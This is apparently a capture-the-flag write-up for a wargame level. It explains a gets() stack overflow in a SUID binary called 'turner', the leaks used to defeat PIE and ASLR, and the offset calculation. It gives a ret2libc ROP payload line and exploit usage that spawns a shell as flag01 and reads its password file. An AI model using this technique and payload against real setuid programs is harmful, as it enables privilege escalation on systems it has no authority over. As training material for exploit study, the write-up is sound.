# level01 — turner (local SUID pwn)

`turner` is SUID **flag01**, PIE, NX, Full RELRO, **no stack canary**. Source: turner.c.

## Vulnerability
`acquire_target()` has `char profile[96]` and reads it with **`gets(profile)`**
(unbounded) → stack overflow. `main` first calls
`setreuid(geteuid(), geteuid())`, so a spawned shell runs with **ruid=euid=flag01**.

## Free leaks
`info_leak()` prints, before the overflow:
- `default_brief`  → defeats PIE (binary base).
- `exit`           → defeats libc ASLR (libc base).

We only need the libc leak: `libc_base = leaked_exit - libc.sym.exit`.

## Stack offset
Function prologue: `push r14/r13/r12/rbp/rbx` (5×8=40) then `sub rsp,0x60` (96).
`gets` buffer is at `rsp`. Saved RIP is at `rsp + 0x60 + 40` = **offset 136**.

## Exploit (ret2libc)
```
payload = b"A"*136 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system)
```
(`ret` keeps the stack 16-byte aligned for system). Gadgets/`/bin/sh`/`system`
are taken from the leaked libc base. `exploit.py` parses the leaks, builds the
chain, sends it, then runs `cat /home/flag01/.pass`.

```
python3 exploit.py           # auto-finds offset (or pass 136)
```

## Result
```
uid=1013(flag01) ...
flag01 .pass -> level02 password   (see ./flag)
```
